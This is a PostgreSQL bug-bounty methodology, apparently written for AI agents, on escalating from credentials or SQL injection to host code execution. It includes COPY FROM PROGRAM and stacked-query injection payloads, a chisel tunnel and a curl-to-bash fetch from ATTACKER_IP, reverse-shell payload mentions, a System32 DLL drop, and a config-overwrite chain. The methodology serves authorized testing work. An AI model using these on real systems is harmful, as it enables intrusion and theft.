---
technology: PostgreSQL
kind: bug-bounty-methodology
audience: ai-agent
version: 1.1
family: databases
evidence: "14 writeups (see ../internal coverage ledger)"
source: "corpus-mined methodology v1.0; enrichment supplement verified against primary advisories (2026-12-03)"
provenance: "corpus-mined from 14 writeups in the writeup corpus + upstream-verified: postgresql.org docs (sql-copy Notes, auth-pg-hba-conf, sql-createextension Caution, release-11 notes), security advisories CVE-2023-39417 / CVE-2024-10979; all commands below traced to corpus writeups unless marked [upstream]. Enrichment 2026-12-03: triage table, VULNERABLE/SECURE pairs, scope discipline, current-year CVE table, coverage closeout and References added; grounded against postgresql.org/support/security advisories CVE-2025-1094, CVE-2025-8714, CVE-2025-8715, CVE-2026-6460, CVE-2026-6464, CVE-2026-6471, CVE-2026-6477 and the postgresql.org docs cited above (all accessed 2026-12-03). Techniques traced to corpus writeups unless marked [upstream] or [advisory]."
last-refresh: 2026-12-03
---

Companion page: [[postgres|PostgreSQL overview]] — what the technology is and where you will meet it. Tool reference notes live in the separate tools vault; Appendix A names the relevant tools in prose.

# PostgreSQL Bug Bounty Methodology

**Scope:** PostgreSQL reached (a) over TCP 5432, (b) over the Unix socket after a foothold, (c) through SQL injection in a front-end app, (d) through a tunnel to an internal/dockerized instance. **Out of scope:** other SQL engines (MySQL/MariaDB, MSSQL, Oracle) — sibling units in this vault.

**Authorization:** everything below presumes written permission. Steps flagged **DESTRUCTIVE** (config overwrite, archive_command, user/role changes, large-object writes) can break production databases — capture pre-state (`SELECT * FROM pg_settings WHERE source='configuration file';`, dump the target config with `lo_export` first) and restore or document on exit.

## Where the money is (triage priority)

PostgreSQL is rarely the front door; it is the escalation engine you reach *after* a foothold. The ranking reflects that: credential replay and role-to-code-execution pay out far more often than a network-exposed 5432. Work the top of this table first on any fresh instance.

| Priority | Class | PostgreSQL shape | Gate | Typical severity |
|---|---|---|---|---|
| 1 | Credential replay → superuser | App config / env / connstring holds the `postgres` (or over-privileged) password; `pg_hba.conf` `trust`/`peer` grants a free superuser socket login | a harvested secret or a `trust`/`peer` row | Critical |
| 2 | Role → RCE via `COPY … FROM PROGRAM` | Session is superuser or holds `pg_execute_server_program` | `\du` shows the role/grant | Critical |
| 3 | SQL injection → stacked-query RCE | Front-end SQLi lands in a privileged session; `;COPY … FROM PROGRAM $$…$$` | injected session is superuser / `pg_execute_server_program` | Critical |
| 4 | Object-creator → RCE (type confusion) | **CVE-2026-6460** and the Nov-2026 type-confusion cluster: a role that can `CREATE`/`ALTER` a table runs code as the server OS user — *no superuser, no COPY* | `CREATE` on a schema + server unpatched (< 18.7/17.12/16.16/15.20/14.25) | Critical |
| 5 | Host file read/write | `COPY TO`/`FROM`, `lo_import`/`lo_export` as server user | superuser / `pg_read_server_files` / `pg_write_server_files` | High–Critical |
| 6 | psql-client injection → RCE (**CVE-2025-1094**) | Invalid-encoding bytes slip a quote past `PQescape*`; psql meta-commands (`\!`, `\gexec`) then run OS commands client-side | input reaches `psql` through libpq escaping on a pre-17.3/16.7/15.11/14.16/13.19 build | High–Critical |
| 7 | Malicious-dump → client RCE | A dump you can influence (object names, or superuser on the origin) runs psql meta-commands when a victim restores it (**CVE-2025-8714/8715**, 2026 pg_dump cluster) | victim restores a plain-format dump via `psql` | High |
| 8 | Data loot / cross-tenant read | `password`/`token`/`auth_user` tables; `pg_read_server_files`; stats-leak and row-security bypass CVEs | an authenticated role | Medium–High |
| 9 | Trusted-extension abuse (**CVE-2023-39417**) | `CREATE EXTENSION` on a vulnerable trusted non-bundled extension runs script SQL as bootstrap superuser | `CREATE` on DB + vulnerable extension present | High |
| 10 | Config / `pg_hba.conf` weakness | `trust`/`md5` lines, wide `listen_addresses`, file-vs-running-config drift | file read or host access | Low–Medium |

The hinge in every row is the same question the overview names: **what does `\du` say, and what version is the server?** Rows 1–3 are the field's dominant payout paths; row 4 is the 2026 change that collapses the old "need superuser" assumption for an unpatched server; rows 6–7 are client-side and apply even when *you* hold the privileged side.

## Decision tree (one screen)

1. Network-reachable 5432 → Phase 1 (fingerprint) → Phase 2 (credentials) → Phase 3.
2. Foothold on the host, no 5432 outside → find the socket / bind address (Phase 1b) → credential harvest (Phase 2) → Phase 3.
3. SQL injection with `UNION SELECT version()` working → Phase 6 (injection → RCE ladder) — check stacked queries first.
4. App creds in hand but DB not reachable → tunnel (chisel / ssh -L) to the DB network → Phase 3.

## Phase 1 — Fingerprinting

```bash
nmap -sV -p 5432 198.51.100.10            # service line: 5432/tcp open postgresql
psql "postgresql://user@example-db-host-mapping:5432/db" -c 'SELECT version();'
```

- On the host: `ss -lntp | grep 5432`, `ls /var/run/postgresql/` (socket `.s.PGSQL.5432`), `docker ps` (image `postgres:16`, `5432/tcp` mapping — field-observed).
- Client banner leaks server version even on failure: `psql -h /tmp -U postgres` printed `psql (18.1 (Debian 18.1-2), server 14.19 (Ubuntu …))` (field-observed).
- SQLi oracle: `0 UNION SELECT version(),'',…` in an injected parameter identifies PostgreSQL and exact build (observed: one chain used `sudo /usr/local/bin/genlabel` with a UNION payload; the error/success split is the oracle).

**Expected output to anchor on.** `SELECT version()` returns one row like `PostgreSQL 15.4 on x86_64-pc-linux-gnu, compiled by gcc …` — the minor (`15.4`) is the number every CVE gate below is keyed to. A refused TCP connect with `FATAL: no pg_hba.conf entry for host "198.51.100.5"` is itself a finding-grade signal: the service is reachable and the HBA is doing the gating, so credential replay (Phase 2) and a `listen_addresses`/HBA review (Phase 8) are both live. `psql: error: connection to server … failed: FATAL: password authentication failed` confirms a role name is valid.

**Decision point — minor version is the whole CVE map.** Record the exact minor the first time you see it and branch: below the Nov-2026 floor (18.7 / 17.12 / 16.16 / 15.20 / 14.25) the type-confusion cluster (Phase 6d) turns a plain `CREATE`-privileged role into RCE; below the Feb-2025 floor (17.3 / 16.7 / 15.11 / 14.16 / 13.19) the libpq quoting bypass (Phase 6e) is in play for any injection that reaches `psql`; below the Nov-2024 floor (17.1 / 16.5 / 15.9 / 14.14 / 13.17 / 12.21) PL/Perl env-var abuse (CVE-2024-10979) is open to any unprivileged role that can reach PL/Perl. Do not act on a third-party "PostgreSQL CVE" list — gate on the minor against postgresql.org/support/security only.

**Evidence to capture:** the full `SELECT version()` string (or the banner line verbatim), the `nmap -sV` service line, and the exact `FATAL:`/`error:` text of any refused connect. These three fix the server identity, the patch level, and the auth posture in one screenshot — the baseline every later claim is diffed against.

## Phase 1b — Local / socket reach

Observed pattern: PostgreSQL bound to loopback only. Reach it directly on the host, or forward:

```bash
# on target: find socket + try peer auth as the OS postgres user
sudo -u postgres psql          # peer auth → superuser, no password
psql -h /tmp -U postgres       # when PGDATA socket dir is /tmp (field-observed)

# tunnel an internal instance to your box (observed: dockerized pg at 172.16.0.x:5432 (the container address from ss/netstat))
./chisel client ATTACKER_IP:1234 R:8002:172.16.0.x:5432
psql -U postgres -h 127.0.0.1 -p 8002
```

**Expected output / decision point.** `sudo -u postgres psql` dropping to a `postgres=#` prompt with no password is peer auth → you are superuser; skip straight to Phase 4/5/6. `ss -lntp | grep 5432` showing `127.0.0.1:5432` (not `0.0.0.0:5432`) confirms loopback-only — tunnel rather than hunt an external path. `ls -la /var/run/postgresql/` lists the socket (`.s.PGSQL.5432`) and, by its owner, the OS account the server runs as (the account `COPY … FROM PROGRAM` and file writes will execute as). **Scope discipline:** forward exactly the one DB port you need; do not sweep the internal /24 for other 5432s unless the rules of engagement name them.

**Evidence to capture:** the `ss`/`netstat` line proving the bind address, the socket listing with owner, and the prompt (or `\conninfo` output: `You are connected to database "…" as user "postgres" … via socket in "/var/run/postgresql"`). That chain documents *how* you reached the instance, which the report needs as much as what you did next.

## Phase 2 — Credential replay (the field's #1 access path)

Harvest locations that produced working `psql` logins in the field, in frequency order:

| Source | Example shape | Observed evidence |
|---|---|---|
| Java/Spring config | `application.properties` with `postgres:<pass>` → `psql -h 127.0.0.1 -U postgres` | field-observed |
| systemd unit | `Environment=DATABASE_URL="postgresql://download:<pass>@localhost:5432/download"` → `psql -U download -h 127.0.0.1 -W download` | field-observed |
| Source code | `create_engine('postgresql://dripmail_dba:<pass>@localhost/dripmail')` | field-observed |
| App-level creds | `psql -h localhost -p 5432 --username=dbuser -W <db>` | 3 observed shapes: incl. `psql -U sentry -W -c 'select … from auth_user'` and `psql -h 127.0.0.1 -U unixusrmgr unix` |
| Bash history | username in `~/.bash_history` + socket connect as that user | field-observed |

Then replay: `PGPASSWORD='<pass>' psql -h 127.0.0.1 -U <role> -d <db>`. If the role is `postgres` and 5432 is loopback-only, you are likely already superuser — go to Phase 4.

**Expected output / decision point.** A successful replay lands you at `<db>=>` (plain role) or `<db>=#` (superuser) — the prompt's final character is the first privilege signal, confirmed by `\du` in Phase 3. A replay that fails with `password authentication failed` but a *valid role name* still maps the account set; `no pg_hba.conf entry` means the method/address pair is refused even with the right password → pivot to the socket (Phase 1b) or a `trust`/`peer` row. **Scope discipline:** replay a harvested credential once. Do not stuff the harvested password across every role you enumerated, and never run a wordlist against `tokenUrl`-equivalents here — a handful of targeted replays, logged, is the whole technique; volume is both noisy and usually out of scope.

The root cause behind the field's #1 path is a design choice in the application, not the database — the app ships its most powerful role in a readable file:

```ini
# VULNERABLE — application runs as the bootstrap superuser, secret in a world-readable file
# application.properties (mode 0644, deployed next to the jar)
spring.datasource.url=jdbc:postgresql://localhost:5432/app
spring.datasource.username=postgres          # superuser
spring.datasource.password=S3cr3tP@ss        # one file read = COPY FROM PROGRAM RCE
```

```ini
# SECURE — least-privilege role, secret out of the artifact, no server-file/program rights
# role provisioned once:  CREATE ROLE app LOGIN PASSWORD '…';
#   GRANT CONNECT ON DATABASE app TO app;  GRANT SELECT,INSERT,UPDATE ON … TO app;
#   (app is NOT superuser and holds none of pg_read_server_files / pg_write_server_files /
#    pg_execute_server_program, so a leaked credential loots data but cannot reach the host)
spring.datasource.username=app
spring.datasource.password=${DB_PASSWORD}     # injected from a secrets store at runtime
```

The report's severity hinges on which of these two the target shipped: a leaked *superuser* credential is Critical (one file read → RCE); a leaked *least-privilege* credential is a data-exposure finding capped by what that role can read. Determine it with `\du` before you write the impact.

**Evidence to capture:** the harvested secret's location (path + line, redacted value), the single successful `psql` banner/`\conninfo`, and the role's privilege line from `\du`. Never paste the live password into the report body.

## Phase 3 — Post-auth enumeration

```sql
\du          -- roles: superuser? pg_read_server_files / pg_write_server_files / CREATE?
\dt          -- tables: look for password/user/token tables (observed: aaapassword, auth_user)
\list        -- databases
SELECT version();
SELECT current_user, session_user;
```

Observed frequency: `\dt`-then-loot-tables and `\du`-then-justify-RCE are the two dominant patterns. In one `\du` case the output was read specifically for the PG 11 default roles ("pg_read_server_files - allows user to read files …").

**Expected `\du` output — read the Attributes column.** A typical dump:

```
                             List of roles
 Role name |                         Attributes
-----------+------------------------------------------------------------
 app       | 
 postgres  | Superuser, Create role, Create DB, Replication, Bypass RLS
 reporter  | Member of: {pg_read_server_files}
```

Decode it against Phase 4: `Superuser` → every primitive is open; a blank Attributes column with `Member of: {pg_execute_server_program}` → `COPY … FROM PROGRAM` without superuser; `{pg_read_server_files}`/`{pg_write_server_files}` → file read/write only. A plain role (blank, no memberships) is not a dead end on an unpatched server — see the decision point below.

**Decision point — plain role + unpatched server = still RCE.** Historically a blank `\du` meant "data loot only." Since the Nov-2026 cluster that is false: if `SELECT has_schema_privilege(current_user, 'public', 'CREATE');` (or any schema) returns `t` and the minor is below the Phase 1 floor, the object-creator type-confusion path (Phase 6d) is open to that plain role. So after `\du`, always run the CREATE-privilege check and compare the minor before concluding you are capped at data.

```sql
SELECT current_setting('server_version');                                   -- minor for the CVE gate
SELECT has_schema_privilege(current_user, 'public', 'CREATE') AS can_create; -- object-creator RCE gate
```

**Evidence to capture:** the `\du` block (roles + attributes), `\dt` listing the loot-bearing tables by name, the `server_version`, and the CREATE-privilege boolean — together they justify every escalation you attempt next and bound the ones you do not.

## Phase 4 — Privilege gates (verify before attempting RCE)

Upstream-verified rule (postgresql.org, sql-copy, Notes): "COPY naming a file or command is only allowed to database superusers or users who are granted one of the roles `pg_read_server_files`, `pg_write_server_files`, or `pg_execute_server_program`."

| You want | You need | Check |
|---|---|---|
| `COPY … FROM PROGRAM 'cmd'` | superuser or `pg_execute_server_program` | `\du` |
| `COPY … TO 'file'` / `FROM 'file'` | superuser or `pg_write_server_files` / `pg_read_server_files` | `\du` |
| `CREATE EXTENSION <trusted>` | `CREATE` on current database (PG 11+ trusted flag) | `SELECT has_database_privilege(current_user, current_database(), 'CREATE');` |
| `lo_import`/`lo_export` | superuser (or `pg_largeobject` write + role) | `\du` |
| config overwrite + `pg_reload_conf()` | superuser | `\du` |
| **object-creator RCE (type confusion)** | only `CREATE` on a schema **+ server below the Nov-2026 floor** | `has_schema_privilege(...,'CREATE')` **and** `server_version` (Phase 6d) |

If `\du` shows a plain app role: on a *patched* server (≥ 18.7/17.12/16.16/15.20/14.25), pivot to data loot only, or hunt a superuser session (SQLi context, cron jobs running `psql -U postgres` via `\i` scripts — see Phase 7 note). On an *unpatched* server the last table row changes the calculus — a plain role that can `CREATE` a table is a code-execution candidate without any of the grants above (Phase 6d). Verify the minor before downgrading a plain role to "loot only."

## Phase 5 — Host file I/O (superuser / granted roles)

```sql
-- read a file into a table
CREATE TABLE f(t TEXT); COPY f FROM '/etc/postgresql/15/main/pg_hba.conf'; SELECT * FROM f;
-- write a file as the server user
COPY (SELECT 'content') TO '/tmp/proof';
```

Large-object variant (works where COPY paths are restricted; the field used it for config and DLL writes):

```sql
SELECT lo_import('/etc/postgresql/15/main/postgresql.conf');       -- OID 16384
SELECT lo_export(16384, '/etc/postgresql/15/main/postgresql.conf'); -- write back after edit
```

Windows shape (observed: DLL drop into System32 via sysnative path):

```
psql.exe -h 127.0.0.1 -p 65432 -U postgres -d servicedesk -c 'create table dll("content" oid);'
psql.exe … -c "insert into dll(content) values(lo_import('C:/users/alice/pwn.dll'))"
psql.exe … -c "select lo_export(content, 'C:/windows/sysnative/pwn.dll') from dll"
```

**Expected output / decision point.** A successful server-side read returns the file's rows (`SELECT * FROM f;` prints `pg_hba.conf` lines); `ERROR: could not open file "…" for reading: Permission denied` means the path exists but the server OS user cannot read it, while `COPY ... ERROR: must be superuser or a member of the pg_read_server_files role` is the privilege gate, not the filesystem — re-check Phase 4. The lowest-noise proof-of-read is a file whose disclosure is harmless but server-scoped: `postgresql.conf`, `pg_hba.conf`, or `SHOW data_directory` then read one config file. **Do not** read `/etc/shadow` or user data "to confirm" — pick the least-sensitive file that proves the primitive.

**Evidence to capture:** the single `COPY`/`lo_*` statement, the returned rows (redacted to the few lines that prove read/write), and for a write, a `SELECT pg_read_file('/tmp/proof');` or `\! cat` confirming the bytes landed. Writes are state-changing — **gate them**: write to `/tmp` (a throwaway path), never over a real config unless the config-overwrite technique (Phase 6c) is the explicit, authorized objective, and record the pre-state first.

## Phase 6 — RCE ladder

### 6a. COPY … FROM PROGRAM (three observed engagements; via SQLi: once)

```sql
DROP TABLE IF EXISTS cmd_exec;
CREATE TABLE cmd_exec(cmd_output text);
COPY cmd_exec FROM PROGRAM 'id';
SELECT * FROM cmd_exec;
```

Payloads seen in the field: `curl http://ATTACKER_IP/shell.sh | bash`, base64 pipe into bash, perl `IO::Socket` reverse shell with doubled single-quotes to escape, fifo `rm /tmp/f;mkfifo /tmp/f;…`.

**Expected output / proof.** `COPY cmd_exec FROM PROGRAM 'id';` followed by `SELECT * FROM cmd_exec;` prints the command's stdout into the table (`uid=…(postgres) gid=…`). `ERROR: must be superuser or a member of the pg_execute_server_program role` is the gate — back to Phase 4. The clean, low-impact proof is `id` (or `hostname`, `whoami`): it demonstrates arbitrary execution as the server OS user without touching anything. Reserve the reverse-shell payloads for engagements that explicitly authorize an interactive foothold, and always re-use the throwaway table name then `DROP TABLE` it.

**Evidence to capture:** the three statements (`CREATE TABLE` / `COPY … FROM PROGRAM 'id'` / `SELECT`), the returned `uid=…` row, and the `DROP TABLE` cleanup — a single screenshot that proves RCE and shows you left no artifact.

### 6b. Via SQL injection (stacked queries)

PostgreSQL supports statement chaining; combine with dollar-quoting to dodge quote escaping (field-observed):

```sql
"', null);DROP TABLE IF EXISTS output; CREATE TABLE output(t TEXT); COPY output FROM PROGRAM 'touch /tmp/proof';-- "
"', null);DROP TABLE IF EXISTS output; CREATE TABLE output(t TEXT); COPY output FROM PROGRAM $$touch /tmp/proof$$;-- "
```

Gate: the injected session must hold superuser/`pg_execute_server_program` (one observed chain confirmed "The on indicates that the user is a superuser" before escalating).

### 6c. postgresql.conf overwrite + archive_command (field-observed)

**DESTRUCTIVE.** Chain: `lo_import` the original `postgresql.conf` → edit the stored large object (append `archive_command = '<command> %f %p'`) → `lo_export` it back over the live path → `SELECT pg_reload_conf();`. Runs as the server user on next archival. Always re-export the pristine config at the end.

### 6d. Object-creator type confusion — CVE-2026-6460 [advisory-verified 2026-12-03; not field-observed]

The single most consequential 2026 change to this ladder: a **type-confusion bug reachable by any role that can create or alter an object executes arbitrary code as the server OS user — no superuser, no granted file/program role, no COPY.** postgresql.org (CVE-2026-6460, CVSS 8.8, AV:N/AC:L/**PR:L**/UI:N) states it "allows an object creator to execute arbitrary code," triggered mainly by `ALTER … SET DATA TYPE` and by DDL sequences such as `ALTER TABLE … ADD COLUMN; ROLLBACK; ALTER TABLE … ADD COLUMN;` — the server fails to track that stored values are not self-identifying, so a stale value of one type is later read as another. It sits inside a large Nov-2026 type-confusion cluster (plpgsql record-field, dropped-column, composite-type-change, portal/cursor use-after-free — all CVSS 8.8, same fix release).

Gate (both must hold):

```sql
SELECT current_setting('server_version');                    -- below 18.7/17.12/16.16/15.20/14.25 ?
SELECT has_schema_privilege(current_user,'public','CREATE'); -- t ?
```

If both are true you have a code-execution path open to a *plain* role — the case Phase 4 historically wrote off. **This is a server-crash-capable primitive** (memory corruption): on a production target, confirm the version gate and the CREATE privilege, document the two-line precondition as the finding, and do **not** fire a memory-corruption payload at a live database to "prove" it. The version-plus-privilege pair is the report; a demonstrated crash is out of scope unless the program explicitly authorizes it on a disposable instance.

**Evidence to capture:** the `server_version` string, the `has_schema_privilege` boolean, and the advisory reference. That trio is a defensible Critical without ever corrupting memory.

### 6e. psql-client injection → RCE — CVE-2025-1094 [advisory-verified 2026-12-03]

This flips the usual direction: the vulnerable component is the **client**. libpq's escaping functions (`PQescapeLiteral`, `PQescapeIdentifier`, `PQescapeString`, `PQescapeStringConn`) fail to neutralize quoting syntax in text that *fails encoding validation* — a crafted invalid-UTF-8 sequence carrying a raw `0x27` (`'`) survives escaping and breaks out of the quoted literal when the string reaches `psql` (postgresql.org, CVE-2025-1094, CVSS 8.1; fixed 17.3 / 16.7 / 15.11 / 14.16 / 13.19, 2025-02-13). Because the injection lands in **psql's own input**, its meta-commands become the escalation — `\!` runs a shell command, `\gexec`/`\g` pipe results back — so a quoting bypass in any pipeline that funnels attacker-controlled bytes through `psql` (import jobs, admin tooling, the `psql`-utility BIG5→EUC_TW/MULE_INTERNAL encoding case the advisory calls out) is **client-side command execution**, not just SQL injection. This is the PostgreSQL root cause behind the BeyondTrust `CVE-2024-12356` chain.

```
# Conceptual shape — an invalid-encoding byte sequence closes the literal so the
# following psql meta-command executes on the host running psql:
#   …<invalid-utf8 + 0x27>; \! id ;…
```

Hunt it where an application or admin script shells out to `psql` (or builds queries with the libpq escape functions) over a pre-Feb-2025 client and passes it user-influenced strings. **Scope discipline:** probe the *encoding* boundary with one crafted value and read the response/error — do not blast meta-command payloads at a production pipeline. The finding is "the escaping is bypassable on this client version," demonstrated minimally.

**Evidence to capture:** the client/libpq version (below the 2025-02-13 floor), the single crafted input, and the observed break-out (a meta-command echo, an encoding error, or a response that proves the quote escaped) — not a delivered reverse shell.

### 6f. Malicious-dump → client RCE at restore time [advisory-verified 2026-12-03; not field-observed]

The 2025–2026 `pg_dump`/`pg_restore` cluster makes **restoring an untrusted dump a client-side RCE**. Two shapes:

- **CVE-2025-8714** (CVSS 8.8): a malicious superuser on the *origin* server plants content that, once a victim restores the plain-format dump with `psql`, runs injected psql meta-commands as the restoring OS user. `pg_dumpall` is affected; `pg_restore` too when generating plain format.
- **CVE-2025-8715** (CVSS 8.8): **any origin user who can name an object** can embed newlines in the name; `pg_dump` fails to neutralize them, so the crafted name carries meta-commands that fire at restore — and can also yield SQL injection on the restore *target* as a superuser. (The Nov-2026 cluster adds siblings: tar-format `restore.sql`, not-null-constraint names, non-plain archive validation — same restore-time class.)

Operationally this cuts both ways. **Offense:** if you control a database (or merely an object name within one) that an administrator will later dump and restore via `psql`, the restore executes your meta-commands on *their* workstation — a lateral/privilege move that never touches the server's `COPY`. **Operator safety:** your own `pg_dump` of a target you do not fully trust, restored with `psql`, runs the *target's* code on *your* box — restore with `pg_restore --dbname` (the advisory's own workaround) into a disposable instance, never `psql -f dump.sql`.

**Evidence to capture:** origin version below the fix floor (17.6 / 16.10 / 15.14 / 14.19 / 13.22 for the 8714/8715 pair), the crafted object name or the control you hold over the dump, and the advisory reference — not a detonation against a real operator's machine.

## Phase 7 — Trusted-extension abuse [upstream-verified; not field-observed]

Two facts compose:

1. PG 11+ extension control files may set `trusted = true`; the docs state installation "will be permitted for anyone who has CREATE privilege on the current database" — the script still runs as the bootstrap superuser (postgresql.org, sql-createextension; measured 2026: `pgcrypto`, `citext`, `uuid-ossp`, `hstore` trusted; `vector`/PostGIS not).
2. CVE-2023-39417 (fixed 11.21/12.16/13.12/14.9/15.4, 2023-08-10; CVSS 7.5): an extension script using `@extowner@`/`@extschema@` inside a quoting construct is SQL-injectable, so **an attacker with only database-level CREATE privilege executes arbitrary code as the bootstrap superuser** when a vulnerable trusted non-bundled extension is installed (no bundled extension was vulnerable).

Operator test: `\dx` for installed extensions + `SELECT has_database_privilege(current_user, current_database(), 'CREATE');` — both true on a pre-Aug-2023 server with a non-bundled trusted extension is a superuser path that never touches COPY.

psql's `\i script.sql` meta-command (execute a local SQL file in-session) is the standard way ops cron drive privileged SQL [upstream, psql docs]; on a box you control, a world-writable script consumed by a root/`sudo` cron entry that calls `psql -f` or `\i` is direct RCE — hunt `/etc/cron*`, `~/.psql_history`, and `psql -f` strings in scripts. (No observed `\i` usage.)

## Phase 8 — pg_hba.conf enumeration [upstream-verified; not field-observed]

After file read (Phase 5) or host access, read the HBA file (`SHOW hba_file;` → read that path). Semantics that matter (postgresql.org, auth-pg-hba-conf): records are `TYPE DATABASE USER ADDRESS METHOD`; **first matching record wins**; `local` = Unix socket, `host`/`hostssl`/`hostnossl` = TCP; methods `trust` (no auth), `peer` (OS user match, socket only), `md5`/`scram-sha-256`, `cert`, `ldap`… Findings: any `trust` line, `peer` on a group you can become, md5 (older, replayable verifier), and `listen_addresses` in `postgresql.conf` wider than intended. Reload required to apply (`pg_reload_conf()`/SIGHUP) — a gap between file and running config is itself reportable.

```conf
# VULNERABLE pg_hba.conf — first-match wins, and these lines come first
# TYPE  DATABASE  USER      ADDRESS          METHOD
host    all       all       0.0.0.0/0        trust     # any network client → superuser, no password
local   all       all                        trust     # any local user → any role, no password
host    all       all       0.0.0.0/0        md5       # replayable md5 verifier, wide-open address
```

```conf
# SECURE pg_hba.conf — narrow addresses, modern method, socket peer only
local   all       all                        peer            # OS-user match, no network exposure
hostssl app       app       10.0.0.0/24      scram-sha-256   # TLS, scoped DB+role+subnet, non-replayable
host    all       all       0.0.0.0/0        reject          # explicit default-deny tail
# listen_addresses = 'localhost'  in postgresql.conf — not '*'
```

Because the file is **first-match**, a single stray `trust` or `0.0.0.0/0` line above the restrictive ones defeats everything below it — read top-down and report the *first* matching record for the identity you can present. **Evidence to capture:** the exact HBA line(s) that match your client (type/database/user/address/method), the `SHOW hba_file;` path, and — if you can read both — the file-vs-`pg_hba_file_rules` running-config delta. Reading the HBA file is non-destructive; capturing it is a Low–Medium finding on its own and the justification for any `trust`/`peer` access you used above.

## Verified CVE table

Weighted to current-year advisories that **define a live technique**, most recent first. All rows verified against postgresql.org/support/security on 2026-12-03. The two older rows carry one line of context only, per the techniques-over-archaeology rule.

| CVE | Component | Gate (attacker precondition) | Impact / technique | Fixed |
|---|---|---|---|---|
| **CVE-2026-6460** | core server (type system) | role with `CREATE` on a schema (`PR:L`); server below fix floor | `ALTER … SET DATA TYPE` type confusion → **arbitrary code as server OS user without superuser or COPY** (Phase 6d) | 18.7 / 17.12 / 16.16 / 15.20 / 14.25 (2026-11-12) |
| CVE-2026-6464 | psql client | attacker influences a `COPY FROM STDIN` data stream to a pre-fix psql | early COPY failure makes psql process subsequent data lines as meta-commands → client-side execution | 18.7 / 17.12 / 16.16 / 15.20 / 14.25 (2026-11-12) |
| CVE-2026-6471 | logical decoding | role able to drive logical decoding | can `dlopen` an arbitrary file → code load (CVSS 7.2) | 18.7 / 17.12 / 16.16 / 15.20 / 14.25 (2026-11-12) |
| CVE-2026-6477 | libpq `lo_*` | **malicious server** a client connects to | server superuser overwrites the *client's* stack memory via large-object calls (CVSS 8.8) — don't `psql` into untrusted servers | 18.7 / 17.12 / 16.16 / 15.20 / 14.25 (2026-11-12) |
| **CVE-2025-8714** | pg_dump / pg_dumpall | malicious **superuser on the origin** server + victim restores plain dump via psql | injected psql meta-commands run as the restoring OS user (Phase 6f) | 17.6 / 16.10 / 15.14 / 14.19 / 13.22 (2025-08-14) |
| **CVE-2025-8715** | pg_dump | **any origin user who can name an object** + victim restores | newline-in-name → meta-commands at restore; also SQLi on restore target as superuser (Phase 6f) | 17.6 / 16.10 / 15.14 / 14.19 / 13.22 (2025-08-14) |
| CVE-2025-8713 | core server (optimizer stats) | low-priv authenticated user (`PR:L`) | leaky operator during planning reads sampled stats past view ACLs / row security (CVSS 3.1) | 17.6 / 16.10 / 15.14 / 14.19 / 13.22 (2025-08-14) |
| **CVE-2025-1094** | libpq escaping / psql | input reaches psql through `PQescape*` on a pre-fix client; or psql-utility BIG5→EUC_TW/MULE_INTERNAL | invalid-encoding byte defeats quoting → SQLi, and via psql meta-commands → **client-side RCE** (Phase 6e); root cause of the BeyondTrust CVE-2024-12356 chain | 17.3 / 16.7 / 15.11 / 14.16 / 13.19 (2025-02-13) |
| CVE-2024-10979 | PL/Perl | unprivileged DB user with PL/Perl reachable | sets process env vars (e.g. `PATH`) → often arbitrary code without an OS account (CVSS 8.8) | 17.1 / 16.5 / 15.9 / 14.14 / 13.17 / 12.21 (2024-11-14) |
| CVE-2023-39417 | core server (extension scripts) | trusted non-bundled extension installed + attacker `CREATE` on DB | SQLi in script `@extowner@`/`@extschema@` → code as bootstrap superuser (Phase 7) | 11.21 / 12.16 / 13.12 / 14.9 / 15.4 (2023-08-10) |

The Nov-2026 release fixed **52** CVEs in one batch, dominated by server-side type-confusion and memory-corruption bugs reachable by low-privilege or object-creator roles (CVE-2026-6460 is the headline; many siblings share the 8.8 rating and the same fix release). The operational takeaway is not the individual IDs but the **class**: a PostgreSQL server more than a few months behind on minor releases is very likely carrying a low-privilege-to-code-execution path that `\du` alone will not reveal — which is why Phase 1's minor-version capture is load-bearing.

Do not carry version-specific claims beyond this table without re-verifying against postgresql.org/support/security — treat any "PostgreSQL CVE" from a third-party list or blog as unverified until checked there (the Nov-2026 batch in particular is widely mis-summarized, and CVSS scores drift between NVD and vendor trackers; the postgresql.org advisory is authoritative).

## Scope and noise discipline — what NOT to do at volume

PostgreSQL work is post-foothold and surgical; almost everything here is a single, logged statement. The failure modes that get operators into trouble are volume and state change, not clever payloads:

- **No credential stuffing / role spraying.** Replay a harvested secret once against the role it belongs to. Do not fan a password across every role from `\du`, and do not brute-force `postgres`/app passwords over 5432 — it is noisy, usually out of scope, and locks nothing useful loose that credential *harvest* (Phase 2) does not.
- **No internal-network port sweeps.** Forward the one DB port you need (Phase 1b). Scanning the container /24 for other 5432s, or probing every neighbor, is reconnaissance the rules of engagement rarely cover.
- **Prove RCE with `id`, not a reverse shell.** `COPY … FROM PROGRAM 'id'` is the whole proof; reserve interactive shells and payload delivery for engagements that authorize a foothold. Always `DROP TABLE` the scratch table.
- **Never fire memory-corruption payloads at a live database.** The 2026 type-confusion/overflow cluster (Phase 6d) is crash-capable. The *finding* is version + privilege precondition; a demonstrated crash needs an explicit, disposable-instance authorization.
- **Writes and config changes are gated and reversible.** Write proofs go to `/tmp`; config overwrite (Phase 6c) captures pre-state and restores the pristine file on exit. Treat `archive_command`, role changes, and `lo_export` over real paths as **DESTRUCTIVE**.
- **Don't connect your `psql`/`pg_dump` to a server you don't trust, and don't restore an untrusted dump with `psql`.** The client-side CVEs (6e, 6f, CVE-2026-6477) make *your* box the target. Use a disposable instance and `pg_restore --dbname`.
- **Loot the minimum that proves the claim.** Read one config file, a single row that proves a password table exists — not the whole `auth_user` table. `pg_dump` of a production database is exfiltration; do it only when the program authorizes it and the finding requires it.
- **Single-request, read-biased by default.** Enumeration (`\du`, `\dt`, `SHOW`, `pg_read_file`) is non-destructive and should be exhausted before any state-changing or execution step.

## Coverage closeout — falsifiable claims

Know when you are done, and be able to defend it. Frame coverage as claims you actively tried to **disprove**: a claim you attacked and could not break is evidence; a ticked checklist is not. For each, record the method, the exact command, the result, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| A network client reaches the instance without credentials | every connect returns `no pg_hba.conf entry` / auth failure; `listen_addresses` is loopback and no `trust` line matches an address you can present (Phase 1, 8) |
| A harvested credential replays to a superuser session | every reachable credential maps to a role whose `\du` shows no `Superuser` and none of the file/program roles (Phase 2–4) |
| A privileged session reaches the host (COPY/program/file) | `\du` denies superuser and `pg_execute/read/write_server_files`, and each primitive returns its must-be-superuser error (Phase 4–6) |
| A plain `CREATE`-privileged role can still execute code | server minor is **at or above** the Nov-2026 floor, closing the object-creator type-confusion path (Phase 6d) |
